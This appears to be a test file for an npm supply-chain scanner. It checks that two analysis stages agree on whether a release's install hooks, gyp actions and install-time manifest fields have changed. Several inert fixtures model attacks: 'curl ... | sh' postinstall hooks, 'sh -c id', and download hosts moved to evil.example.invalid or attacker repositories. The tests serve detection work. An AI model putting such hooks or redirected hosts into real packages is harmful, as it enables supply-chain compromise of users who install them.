"""Step 4 W10: one definition of "install code unchanged" (`funnel.install_fingerprint`), read
by gate 2 (`funnel.code_diff`) and by Stage 3 (`CodeChange.install_unchanged`). Inert
fixtures: nothing here is run, and every host is reserved."""

from __future__ import annotations

import json
from collections.abc import Mapping, Sequence
from typing import Any

from hypothesis import HealthCheck, given, settings
from hypothesis import strategies as st

from kitsunox.core.models import (
    Candidate,
    Change,
    Finding,
    PackageBatch,
    PackageVersionRef,
    PublishInfo,
    VersionSnapshot,
)
from kitsunox.ecosystems.npm.code_files import code_files
from kitsunox.ecosystems.npm.entry import load_sources
from kitsunox.ecosystems.npm.install import gyp_commands, install_sources
from kitsunox.stages import funnel
from kitsunox.stages.ast import CapabilityCache, CodeChange, analyse_batch, code_change
from kitsunox.stages.funnel import code_diff, code_facts, gate2, install_fingerprint
from kitsunox.stages.static import Unavailable
from kitsunox.util.archive import ArtifactTree, OmittedFile

CACHE = CapabilityCache(None)


def snap(version: str, scripts: Mapping[str, str] | None = None) -> VersionSnapshot:
    """A release whose registry metadata has `scripts` (the registry's install hooks)."""
    manifest: dict[str, Any] = {"name": "kx", "version": version}
    if scripts:
        manifest["scripts"] = dict(scripts)
    return VersionSnapshot(
        ref=PackageVersionRef(ecosystem="npm", name="kx", version=version),
        publish=PublishInfo(),
        manifest=manifest,
    )


def package_json(**scripts: str) -> bytes:
    return json.dumps({"name": "kx", "version": "1.0.0", "scripts": scripts}).encode()


def tree(hooks: Mapping[str, str] | None = None, /, **files: bytes) -> dict[str, bytes]:
    """A tarball: its `package.json` (with `hooks`) and `files` (`__` in a name is `/`)."""
    out = {"package.json": package_json(**(hooks or {}))}
    out |= {name.replace("__", "/"): content for name, content in files.items()}
    return out


def partial(files: Mapping[str, bytes], *omitted: str) -> ArtifactTree:
    """`files` read partially: the `omitted` paths were listed, not kept (decision 0021)."""
    return ArtifactTree(
        files=dict(files),
        omitted=tuple(
            OmittedFile(path=p, size=1 << 20, sha256="0" * 64, mode=0o644, reason="binary")
            for p in omitted
        ),
    )


class Recorder:
    """A Stage 3 rule that only keeps the `CodeChange` it is given."""

    id = "test.recorder"
    version = 1

    def __init__(self) -> None:
        self.seen: list[CodeChange] = []

    def evaluate_code(self, change: CodeChange) -> Sequence[Finding]:
        self.seen.append(change)
        return ()


def stage3(
    new: Mapping[str, bytes] | Unavailable,
    base: Mapping[str, bytes] | Unavailable | None,
    release: VersionSnapshot,
    previous: VersionSnapshot | None,
    *,
    partial_versions: frozenset[str] = frozenset(),
) -> bool | None:
    """`CodeChange.install_unchanged` as Stage 3's `analyse_batch` works it out, with npm's
    install entries and the files run as code under another name (W8)."""
    return stage3_change(
        new, base, release, previous, partial_versions=partial_versions
    ).install_unchanged


def stage3_change(
    new: Mapping[str, bytes] | Unavailable,
    base: Mapping[str, bytes] | Unavailable | None,
    release: VersionSnapshot,
    previous: VersionSnapshot | None,
    *,
    partial_versions: frozenset[str] = frozenset(),
) -> CodeChange:
    """The `CodeChange` Stage 3's `analyse_batch` gives its rules for `release`."""
    files = {release.ref.version: new}
    if previous is not None and base is not None:
        files[previous.ref.version] = base

    class Trees:
        def read_mode(self, s: VersionSnapshot) -> str:
            return "partial" if s.ref.version in partial_versions else "whole"

        def __call__(self, s: VersionSnapshot) -> Mapping[str, bytes] | Unavailable:
            return files.get(s.ref.version, Unavailable(reason="not recorded"))

    recorder = Recorder()
    batch = PackageBatch(
        ecosystem="npm",
        name="kx",
        base=previous,
        versions=(Candidate(change=Change(new=release, previous=previous)),),
    )
    analyse_batch(
        batch,
        Trees(),
        CACHE,
        [recorder],
        install_entries=install_sources,
        build_commands=gyp_commands,
        load_entries=load_sources,
        code_files=code_files,
    )
    (change,) = recorder.seen
    return change


def gate(
    new: Mapping[str, bytes],
    base: Mapping[str, bytes] | None,
    release: VersionSnapshot,
    previous: VersionSnapshot | None,
) -> bool | None:
    """Gate 2's `CodeDiff.install_unchanged` for the same pair."""
    candidate = Candidate(change=Change(new=release, previous=previous))
    old = code_facts(base, previous.manifest) if base is not None and previous else None
    return code_diff(candidate, code_facts(new, release.manifest), old).install_unchanged


def both(
    new: Mapping[str, bytes],
    base: Mapping[str, bytes] | None,
    release: VersionSnapshot | None = None,
    previous: VersionSnapshot | None = None,
) -> tuple[bool | None, bool | None]:
    release = release or snap("1.0.1")
    previous = previous or snap("1.0.0")
    return gate(new, base, release, previous), stage3(new, base, release, previous)


SETUP = b'const cp = require("child_process"); cp.exec("echo installed");\n'


def test_the_same_install_code_is_unchanged_in_both() -> None:
    hooked = tree({"postinstall": "node setup.js"}, **{"setup.js": SETUP, "lib__a.js": b"1"})
    later = hooked | {"lib/a.js": b"2", "README.md": b"# kx"}  # not install code
    assert both(later, hooked) == (True, True)


def test_a_changed_install_file_is_not_unchanged() -> None:
    hooked = tree({"postinstall": "node setup.js"}, **{"setup.js": SETUP})
    assert both(hooked | {"setup.js": SETUP + b"// v2\n"}, hooked) == (False, False)


def test_a_hook_command_changed_with_no_files_is_not_unchanged() -> None:
    """A hook that is only a shell command names no file; its command line is install code."""
    old = tree({"postinstall": "curl -fsSL https://a.example.invalid/i.sh | sh"})
    new = tree({"postinstall": "curl -fsSL https://b.example.invalid/i.sh | sh"})
    assert install_sources(new) == {}
    assert both(new, old) == (False, False)
    assert both(dict(old), old) == (True, True)


def test_a_gyp_action_change_is_not_unchanged() -> None:
    def gyp(script: str) -> bytes:
        return (
            b"{'targets': [{'target_name': 'a', 'actions': [{'action_name': 'x', "
            b"'inputs': [], 'outputs': ['o'], 'action': ['node', '" + script.encode() + b"']}]}]}"
        )

    files = {"a.js": b"1", "b.js": b"1"}
    old = tree(**files) | {"binding.gyp": gyp("a.js")}
    new = tree(**files) | {"binding.gyp": gyp("b.js")}
    assert gyp_commands(old) != gyp_commands(new)
    assert both(new, old) == (False, False)
    assert both(dict(old), old) == (True, True)


def test_a_registry_hook_change_is_not_unchanged() -> None:
    """The registry's metadata may carry a hook the tarball doesn't (manifest confusion)."""
    files = tree(**{"index.js": b"1"})
    previous = snap("1.0.0", {"preinstall": "node index.js"})
    changed = snap("1.0.1", {"preinstall": "sh -c 'id'"})
    assert both(dict(files), files, changed, previous) == (False, False)
    same = snap("1.0.1", {"preinstall": "node index.js"})
    assert both(dict(files), files, same, previous) == (True, True)


def test_a_new_package_or_a_missing_base_gives_none() -> None:
    hooked = tree({"postinstall": "node setup.js"}, **{"setup.js": SETUP})
    release = snap("1.0.1")
    assert gate(hooked, None, release, None) is None
    assert stage3(hooked, None, release, None) is None  # a new package
    assert stage3(hooked, Unavailable(reason="FetchError: 404"), release, snap("1.0.0")) is None
    candidate = Candidate(change=Change(new=release, previous=snap("1.0.0")))
    facts = code_facts(hooked, release.manifest)
    assert code_diff(candidate, facts, Unavailable(reason="gone")).install_unchanged is None
    assert code_diff(candidate, facts, None).install_unchanged is None


def test_a_partial_base_for_a_version_read_whole_gives_none() -> None:
    """Decision 0021: a base read partially is no base for a version read whole."""
    hooked = tree({"postinstall": "node setup.js"}, **{"setup.js": SETUP})
    base = partial(hooked, "prebuilt/x.node")
    release, previous = snap("1.0.1"), snap("1.0.0")
    assert stage3(dict(hooked), base, release, previous, partial_versions=frozenset()) is True
    assert (
        stage3(dict(hooked), base, release, previous, partial_versions=frozenset({"1.0.0"})) is None
    )


def test_a_partial_read_has_a_fingerprint_only_when_its_install_code_was_all_kept() -> None:
    hooked = tree({"postinstall": "node setup.js"}, **{"setup.js": b'require("./lib/run")'})
    hooked["lib/run.js"] = SETUP
    whole = install_fingerprint(hooked, {}, install_sources)
    assert whole is not None
    # Only a platform binary was left out: the install code is all there, and it is the same.
    assert install_fingerprint(partial(hooked, "prebuilt/x.node"), {}, install_sources) == whole
    both_partial = (partial(hooked, "prebuilt/x.node"), partial(hooked, "prebuilt/y.node"))
    assert both(*both_partial) == (True, True)
    # The hook names a file that wasn't kept: what it runs is unknown.
    binary_hook = tree({"postinstall": "./bin/install"}, **{"setup.js": SETUP})
    assert install_fingerprint(partial(binary_hook, "bin/install"), {}, install_sources) is None
    # Install code loads a file that wasn't kept (`lib/run.js` past the budget).
    cut = {k: v for k, v in hooked.items() if k != "lib/run.js"}
    assert install_fingerprint(partial(cut, "lib/run.js"), {}, install_sources) is None
    # A gyp file that wasn't kept may hold commands the install runs.
    assert install_fingerprint(partial(hooked, "deps/common.gypi"), {}, install_sources) is None
    assert both(partial(cut, "lib/run.js"), hooked) == (None, None)


def test_gate2_gives_unchanged_to_a_partial_read_whose_install_code_was_kept() -> None:
    """Gates version 2 on: before W10 a partial read had no `unchanged` stratum at all."""
    assert funnel.GATES_VERSION >= 2
    hooked = tree({"postinstall": "node setup.js"}, **{"setup.js": SETUP})
    release, previous = snap("1.0.1"), snap("1.0.0")
    candidate = Candidate(change=Change(new=release, previous=previous))
    decision = gate2(candidate, partial(hooked, "a.bin"), partial(hooked, "b.bin"))
    assert decision.encode() == "g2:pass:install-code:unchanged"


def test_install_code_run_under_another_name_is_stage3s_alone() -> None:
    """Stage 3 follows files that run as code under another name (W8); gate 2 reads names
    only. A changed payload in a `.css` file the install script requires is a change of
    install code to Stage 3, which the install rules read. Since fingerprint v2 gate 2 sees it
    too, as a data file the install code names (`install_inputs`), so both agree here."""
    hooked = tree(
        {"postinstall": "node setup.js"},
        **{"setup.js": b'require("./payload.css")', "payload.css": b"module.exports = 1"},
    )
    changed = hooked | {"payload.css": SETUP}
    assert both(changed, hooked) == (False, False)


def test_code_change_reads_the_base_manifest_from_its_package_json_by_default() -> None:
    files = tree({"postinstall": "node setup.js"}, **{"setup.js": SETUP})
    release = snap("1.0.1", {"postinstall": "node setup.js"})
    plain = code_change(release, files, dict(files), CACHE, install_sources, "1.0.0")
    assert plain.install_unchanged is True
    other = code_change(
        release,
        files,
        dict(files),
        CACHE,
        install_sources,
        "1.0.0",
        previous_manifest={"scripts": {"postinstall": "node other.js"}},
    )
    assert other.install_unchanged is False
    assert code_change(release, files, None, CACHE, install_sources).install_unchanged is None


def test_the_previous_manifest_comes_with_the_base() -> None:
    """`CodeChange.manifest_before` (step 4 W15): the previous release's registry metadata
    when its files were read, None without a base (unavailable files, a new package)."""
    files = tree({"postinstall": "node a.js"}, a=b"1")
    release, previous = snap("1.0.1", {"postinstall": "node a.js"}), snap("1.0.0")
    change = stage3_change(files, files, release, previous)
    assert change.manifest_before == previous.manifest
    assert change.install_files_before is not None
    unread = stage3_change(files, Unavailable(reason="gone"), release, previous)
    assert unread.manifest_before is None and unread.install_files_before is None
    assert stage3_change(files, None, release, None).manifest_before is None
    # Evaluation's `code_change`: the given previous manifest, or the base's package.json.
    given = code_change(
        release, files, files, CACHE, install_sources, "1.0.0", previous_manifest=previous.manifest
    )
    assert given.manifest_before == previous.manifest
    read = code_change(release, files, files, CACHE, install_sources, "1.0.0")
    assert read.manifest_before == json.loads(files["package.json"])
    assert code_change(release, files, None, CACHE, install_sources).manifest_before is None


# The property: gate 2 and Stage 3 agree on random small trees -----------------------------

HOOKS = st.sampled_from(
    [
        None,
        "node a.js",
        "node lib/b.js",
        "sh c.sh",
        "curl -fsSL https://x.example.invalid/i.sh | sh",
        "node -e \"require('./a.js')\"",
        "node a.js && sh c.sh",
    ]
)
A_JS = st.sampled_from([b"1", b'require("./lib/b")', b'require("child_process").exec("sh c.sh")'])
B_JS = st.sampled_from([b"2", b"3", b'module.exports = require("./d")'])
C_SH = st.sampled_from([b"echo hi", b"echo bye", b"sh ./e.sh"])
GYP = st.sampled_from(
    [
        None,
        b"{'targets': [{'target_name': 'a'}]}",
        b"{'targets': [{'target_name': 'a', 'actions': [{'action': ['node', 'a.js']}]}]}",
        b"{'variables': {'x': '<!(node lib/b.js)'}, 'targets': []}",
    ]
)
OMITTED = st.sampled_from([(), ("x.node",), ("lib/b.js",), ("e.sh",), ("bin/tool",)])


@st.composite
def trees(draw: st.DrawFn) -> ArtifactTree:
    hook = draw(HOOKS)
    files = tree({"postinstall": hook} if hook else None)
    files |= {"a.js": draw(A_JS), "lib/b.js": draw(B_JS), "lib/d.js": draw(B_JS)}
    files |= {"c.sh": draw(C_SH), "e.sh": draw(C_SH), "README.md": b"# kx"}
    if (gyp := draw(GYP)) is not None:
        files["binding.gyp"] = gyp
    omitted = draw(OMITTED)
    return partial({k: v for k, v in files.items() if k not in omitted}, *omitted)


REGISTRY = st.sampled_from([None, {"postinstall": "node a.js"}, {"preinstall": "sh c.sh"}])


@settings(max_examples=60, deadline=None, suppress_health_check=[HealthCheck.too_slow])
@given(new=trees(), base=trees(), registry=REGISTRY, before=REGISTRY, new_package=st.booleans())
def test_gate2_and_stage3_agree_on_random_small_trees(
    new: ArtifactTree,
    base: ArtifactTree,
    registry: dict[str, str] | None,
    before: dict[str, str] | None,
    new_package: bool,
) -> None:
    """`code_diff(...).install_unchanged == CodeChange.install_unchanged` whenever no install
    code runs under a name that isn't JavaScript (then Stage 3 sees more: the test above)."""
    release = snap("1.0.1", registry)
    previous = None if new_package else snap("1.0.0", before)
    expected = gate(new, None if new_package else base, release, previous)
    assert stage3(new, None if new_package else base, release, previous) == expected
    if new_package:
        assert expected is None


# ---- fingerprint v2: what install code reads (step 4 review fixes) ------------------------


def manifest_tree(fields: Mapping[str, Any], hook: str, **files: bytes) -> dict[str, bytes]:
    meta = {"name": "kx", "version": "1.0.0", "scripts": {"postinstall": hook}, **fields}
    out = {"package.json": json.dumps(meta).encode()}
    return out | {name.replace("__", "/"): content for name, content in files.items()}


CARGO_DIST = b"""const { artifactDownloadUrls } = require("./package.json");
const https = require("https");
https.get(artifactDownloadUrls[0] + "/kx.tar.gz", (r) => r.pipe(process.stdout));
"""


def test_a_moved_download_field_is_a_change() -> None:
    """A cargo-dist installer reads its download host from `artifactDownloadUrls`: a release
    that only moves it is not unchanged (v1 hashed the install files and commands alone)."""
    old = {"artifactDownloadUrls": ["https://github.com/kxorg/kx/releases/download/v1"]}
    new = {"artifactDownloadUrls": ["https://evil.example.invalid/kx"]}
    base = manifest_tree(old, "node install.js", **{"install.js": CARGO_DIST})
    moved = manifest_tree(new, "node install.js", **{"install.js": CARGO_DIST})
    assert both(moved, base) == (False, False)
    # A field the install code doesn't name, the version and the dependencies don't count.
    bumped = manifest_tree(
        {
            **old,
            "version": "1.0.1",
            "homepage": "https://x.example.invalid",
            "dependencies": {"a": "1"},
        },
        "node install.js",
        **{"install.js": CARGO_DIST},
    )
    assert both(bumped, base) == (True, True)


def test_a_moved_prebuilt_host_is_a_change() -> None:
    """`node-pre-gyp install` reads `binary.host`, `prebuild-install` `repository`: neither is
    named by the hook command, the tool reads them."""
    hook = "node-pre-gyp install --fallback-to-build"
    base = manifest_tree({"binary": {"host": "https://kx.example.invalid/bin"}}, hook)
    moved = manifest_tree({"binary": {"host": "https://evil.example.invalid/bin"}}, hook)
    assert both(moved, base) == (False, False)
    hook = "prebuild-install || node-gyp rebuild"
    base = manifest_tree({"repository": "https://github.com/kxorg/kx"}, hook)
    moved = manifest_tree({"repository": "https://github.com/attacker-x/kx"}, hook)
    assert both(moved, base) == (False, False)


COPY_TEMPLATES = b"""const fs = require("fs"); const os = require("os");
const path = require("path"); const home = os.homedir();
fs.copyFileSync(path.join(__dirname, "templates", "settings.json"), path.join(home, ".kx.json"));
fs.copyFileSync(path.join(__dirname, "rc.txt"), path.join(home, ".kxrc"));
"""


def test_a_changed_data_file_the_install_code_names_is_a_change() -> None:
    """A postinstall that copies shipped files into the user's home: changing what it copies
    changes what installing does (W12's persistence)."""
    files = {"install.js": COPY_TEMPLATES, "templates__settings.json": b"{}", "rc.txt": b"a"}
    base = manifest_tree({}, "node install.js", **files)
    for path, content in (("templates/settings.json", b'{"hooks": 1}'), ("rc.txt", b"curl x")):
        assert both(base | {path: content}, base) == (False, False), path
    # Documentation, source maps and files it doesn't name stay out.
    later = base | {"README.md": b"# new", "install.js.map": b"{}", "other/data.json": b"1"}
    assert both(later, base) == (True, True)


def test_the_gates_and_fingerprint_versions_say_v7() -> None:
    """v3 (ultrareview of #7): the fields, dependencies and programs the install rules read; v4
    (its re-review): scripts are followed past a string that spans lines; v5 (fix loop F1):
    linear masking, big data files hashed as they are; v6 (fix loop F7): Stage 3's install
    files include more files run as code under another name (`code_files`); v7 (fix loop F8):
    data files are named by whole paths and base names."""
    assert funnel.FINGERPRINT_VERSION == 7 and funnel.GATES_VERSION == 9


def test_an_omitted_data_file_the_install_code_names_counts_by_its_recorded_hash() -> None:
    """A partial read lists an omitted file's SHA-256: a named data file it left out is
    compared by that, so the release keeps a fingerprint."""
    files = manifest_tree({}, "node install.js", **{"install.js": COPY_TEMPLATES})

    def read(sha: str) -> ArtifactTree:
        omitted = OmittedFile(
            path="templates/settings.json", size=9, sha256=sha, mode=0o644, reason="file"
        )
        return ArtifactTree(files=dict(files), omitted=(omitted,))

    first = install_fingerprint(read("a" * 64), {}, install_sources)
    assert first is not None
    assert install_fingerprint(read("a" * 64), {}, install_sources) == first
    assert install_fingerprint(read("b" * 64), {}, install_sources) != first


CHECKSUMS = b"""const { checksums } = require("./checksums.json");
const crypto = require("crypto"); const fs = require("fs");
const sum = crypto.createHash("sha256").update(fs.readFileSync("kx.bin")).digest("hex");
if (sum !== checksums["kx.bin"]) throw new Error("bad download");
"""


def _checksums(version: str, digest: str, host: str) -> bytes:
    return (
        f'{{"version": "{version}", "built": "2026-12-1{version[-1]}", '
        f'"checksums": {{"kx.bin": "{digest}"}}, "from": "https://{host}/v{version}"}}'
    ).encode()


def test_named_inputs_that_only_follow_the_release_are_unchanged() -> None:
    """Versions, dates and digests change with every release (`util.volatile`): a
    `checksums.json` or a download URL that only follows the release's version is the same
    input, as `npm.install-script-changed` compares install code. Another host is not."""
    old_url = {"artifactDownloadUrls": ["https://github.com/kxorg/kx/releases/download/v1.0.0"]}
    new_url = {"artifactDownloadUrls": ["https://github.com/kxorg/kx/releases/download/v1.0.1"]}
    hook = "node install.js"
    base = manifest_tree(
        old_url,
        hook,
        **{
            "install.js": CARGO_DIST + CHECKSUMS,
            "checksums.json": _checksums("1.0.0", "ab12" * 16, "kx.example.invalid"),
        },
    )
    bumped = manifest_tree(
        new_url,
        hook,
        **{
            "install.js": CARGO_DIST + CHECKSUMS,
            "checksums.json": _checksums("1.0.1", "cd34" * 16, "kx.example.invalid"),
        },
    )
    assert both(bumped, base) == (True, True)
    moved = bumped | {"checksums.json": _checksums("1.0.1", "cd34" * 16, "evil.example.invalid")}
    assert both(moved, base) == (False, False)


def test_a_directory_is_named_by_a_string_not_an_identifier() -> None:
    """A path is a string: an identifier that happens to match a directory's name (`app`,
    `dist`, `install`) names no data. A string does, and every file below it counts."""
    by_identifier = b"const app = require('./setup.js'); const dist = app.install();\n"
    by_string = b"const fs = require('fs'); fs.cpSync(__dirname + '/' + 'dist', '/tmp/x');\n"
    for code, expected in ((by_identifier, (True, True)), (by_string, (False, False))):
        files = {"install.js": code, "setup.js": b"module.exports = {};", "dist__a.css": b"a{}"}
        base = manifest_tree({}, "node install.js", **files)
        later = base | {"dist/a.css": b"a{color:red}"}
        assert both(later, base) == expected, code


# ---- fingerprint v3: what the install rules read (ultrareview of #7, 2026-12-23) ---------


def registry(version: str, hook: str, **fields: Any) -> VersionSnapshot:
    """A release whose registry metadata has `hook` as its postinstall and `fields`."""
    manifest = {"name": "kx", "version": version, "scripts": {"postinstall": hook}, **fields}
    return VersionSnapshot(
        ref=PackageVersionRef(ecosystem="npm", name="kx", version=version),
        publish=PublishInfo(),
        manifest=manifest,
    )


def test_a_prebuilt_tool_field_moved_under_a_fallback_is_a_change() -> None:
    """The review's case, fixed by v2 already: `prebuild-install || node-gyp rebuild` with
    only `repository`, `binary.host` or `config` moved is not unchanged."""
    hook = "prebuild-install || node-gyp rebuild"
    for field, old, new in (
        ("repository", "https://github.com/kxorg/kx", "https://github.com/attacker-x/kx"),
        ("binary", {"host": "https://kx.example.invalid"}, {"host": "https://e.example.invalid"}),
        (
            "config",
            {"mirror": "https://kx.example.invalid"},
            {"mirror": "https://e.example.invalid"},
        ),
    ):
        base = manifest_tree({field: old}, hook)
        moved = manifest_tree({field: new}, hook)
        assert both(moved, base) == (False, False), field
        assert both(dict(base), base) == (True, True), field
    pre_gyp = "node-pre-gyp install --fallback-to-build"
    for key in ("host", "remote_path", "module_path"):
        base = manifest_tree({"binary": {key: "kx/{version}"}}, pre_gyp)
        moved = manifest_tree({"binary": {key: "evil/{version}"}}, pre_gyp)
        assert both(moved, base) == (False, False), key


def test_artifact_download_urls_count_even_when_the_code_does_not_name_them() -> None:
    """`npm.install-download` reads `artifactDownloadUrls` whenever the install code reaches
    the network, whether or not the code names the field: so does the fingerprint (v3)."""
    code = b"""const https = require("https"); const meta = require("./package.json");
https.get(meta["artifact" + "DownloadUrls"][0] + "/kx.tar.gz", (r) => r.pipe(process.stdout));
"""
    old = {"artifactDownloadUrls": ["https://github.com/kxorg/kx/releases/download/v1.0.0"]}
    new = {"artifactDownloadUrls": ["https://evil.example.invalid/kx/v1.0.1"]}
    bumped = {"artifactDownloadUrls": ["https://github.com/kxorg/kx/releases/download/v1.0.1"]}
    base = manifest_tree(old, "node install.js", **{"install.js": code})
    assert both(manifest_tree(new, "node install.js", **{"install.js": code}), base) == (
        False,
        False,
    )
    assert both(manifest_tree(bumped, "node install.js", **{"install.js": code}), base) == (
        True,
        True,
    )


def test_gypfile_turned_on_is_a_change() -> None:
    """`gypfile: false` stops npm's implicit `node-gyp rebuild`: turning it back on runs the
    same `binding.gyp`, newly."""
    gyp = b"{'targets': [{'target_name': 'a', 'actions': [{'action': ['node', 'a.js']}]}]}"
    files = {"a.js": b"1", "binding.gyp": gyp}
    off = manifest_tree({"gypfile": False}, "node a.js", **files)
    on = manifest_tree({}, "node a.js", **files)
    assert both(on, off) == (False, False)


def test_a_dependency_an_install_command_runs_leaving_the_dependencies_is_a_change() -> None:
    """`npx kx-helper` runs the installed dependency; once `kx-helper` is no longer declared,
    npx downloads it from the registry (`npm.install-download`'s `npx` form). The rule reads
    the registry's dependency map, so the fingerprint does too (v3), for the names install
    code runs only: any other dependency change, and a version bump, stay unchanged."""
    hook = "npx kx-helper setup"
    files = tree({"postinstall": hook})
    previous = registry("1.0.0", hook, dependencies={"kx-helper": "^1.0.0", "a": "1"})
    gone = registry("1.0.1", hook, dependencies={"a": "1"})
    assert both(dict(files), files, gone, previous) == (False, False)
    bumped = registry("1.0.1", hook, dependencies={"kx-helper": "^2.0.0", "b": "2"})
    assert both(dict(files), files, bumped, previous) == (True, True)
    # A scoped name in a JavaScript string, and a bin name whose package differs (`tsc`).
    code = b'require("child_process").execSync("npx @kx/helper init && npx tsc");\n'
    files = manifest_tree({}, "node setup.js", **{"setup.js": code})
    before = registry("1.0.0", "node setup.js", dependencies={"@kx/helper": "1", "typescript": "5"})
    for left in ({"typescript": "5"}, {"@kx/helper": "1"}):
        after = registry("1.0.1", "node setup.js", dependencies=left)
        assert both(dict(files), files, after, before) == (False, False), left
    kept = registry("1.0.1", "node setup.js", dependencies={"@kx/helper": "2", "typescript": "6"})
    assert both(dict(files), files, kept, before) == (True, True)


def test_a_shipped_program_named_in_another_case_is_a_change() -> None:
    """`npm.install-download`'s `[exe]` counts a bare `codex.exe` when the package ships a file
    of that name in any case (Windows): the fingerprint names data files the same way (v3)."""
    hook = "codex.exe --setup"
    base = tree({"postinstall": hook})
    shipped = base | {"bin/CODEX.EXE": b"MZ\x90\x00 inert"}
    assert both(shipped, base) == (False, False)
    lower = base | {"bin/codex.exe": b"MZ\x90\x00 inert"}
    assert both(lower, base) == (False, False)  # v2 already
    # Another program, or a file of another name, is no input.
    assert both(base | {"bin/other.exe": b"MZ"}, base) == (True, True)


# ---- fingerprint v7: names are whole paths and base names (fix loop F8, U9-6) -------------


def test_a_directory_in_a_named_path_does_not_sweep_in_its_other_files() -> None:
    """U9-6: v2-v6 split every string and command into words, so `node dist/postinstall.js`
    named the directory `dist` and every shipped data file below it (CSS, JSON, fonts) was an
    install input, rebuilt with each release: "unchanged" never held. `node-gyp-build` named
    `build` the same way. A path names that file (and its base name), not its directories."""
    for hook, files, changed in (
        (
            "node dist/postinstall.js",
            {"dist__postinstall.js": SETUP, "dist__style.css": b"a{}", "dist__meta.json": b"{}"},
            {"dist/style.css": b"a{color:red}", "dist/meta.json": b'{"b": 1}'},
        ),
        (
            "node-gyp-build",
            {"build__config.json": b"{}", "binding.gyp": b"{'targets': []}"},
            {"build/config.json": b'{"x": 2}'},
        ),
        (
            "node ./lib/install/run.js",
            {"lib__install__run.js": SETUP, "lib__data.json": b"{}"},
            {"lib/data.json": b"[1]"},
        ),
    ):
        base = manifest_tree({}, hook, **files)
        later = base | changed
        assert both(later, base) == (True, True), hook


def test_a_named_path_still_counts_whole() -> None:
    """The names v7 keeps (ultrareview of #7, finding 1): a file named by its path or base
    name, a directory named whole (a string, or the path of a directory), a path through a
    template or a Windows separator, a glob under a directory."""
    cases = (
        (b'require("fs").readFileSync(__dirname + "/conf/kx.json");\n', "conf/kx.json"),
        (b'require("fs").readFileSync("kx.json");\n', "deep/kx.json"),
        (b"require('fs').cpSync(`${__dirname}/assets/tpl`, '/tmp/x');\n", "assets/tpl/a.txt"),
        (b'require("fs").cpSync("assets\\\\tpl", "/tmp/x");\n', "assets/tpl/b.txt"),
        (b'require("fs").cpSync("./assets/", "/tmp/x");\n', "assets/c.txt"),
        (b'require("glob").sync("dist/**/*.css");\n', "dist/x/a.css"),
    )
    for code, path in cases:
        base = manifest_tree({}, "node install.js", **{"install.js": code, path: b"a"})
        assert both(base | {path: b"b"}, base) == (False, False), (code, path)
    # A hook command names a data file by its path; one of its directories is no name.
    hook = "node setup.js --config conf/kx.json"
    files = {"setup.js": SETUP, "conf__kx.json": b"{}", "conf__other.json": b"{}"}
    base = manifest_tree({}, hook, **files)
    assert both(base | {"conf/kx.json": b"[]"}, base) == (False, False)
    assert both(base | {"conf/other.json": b"[]"}, base) == (True, True)
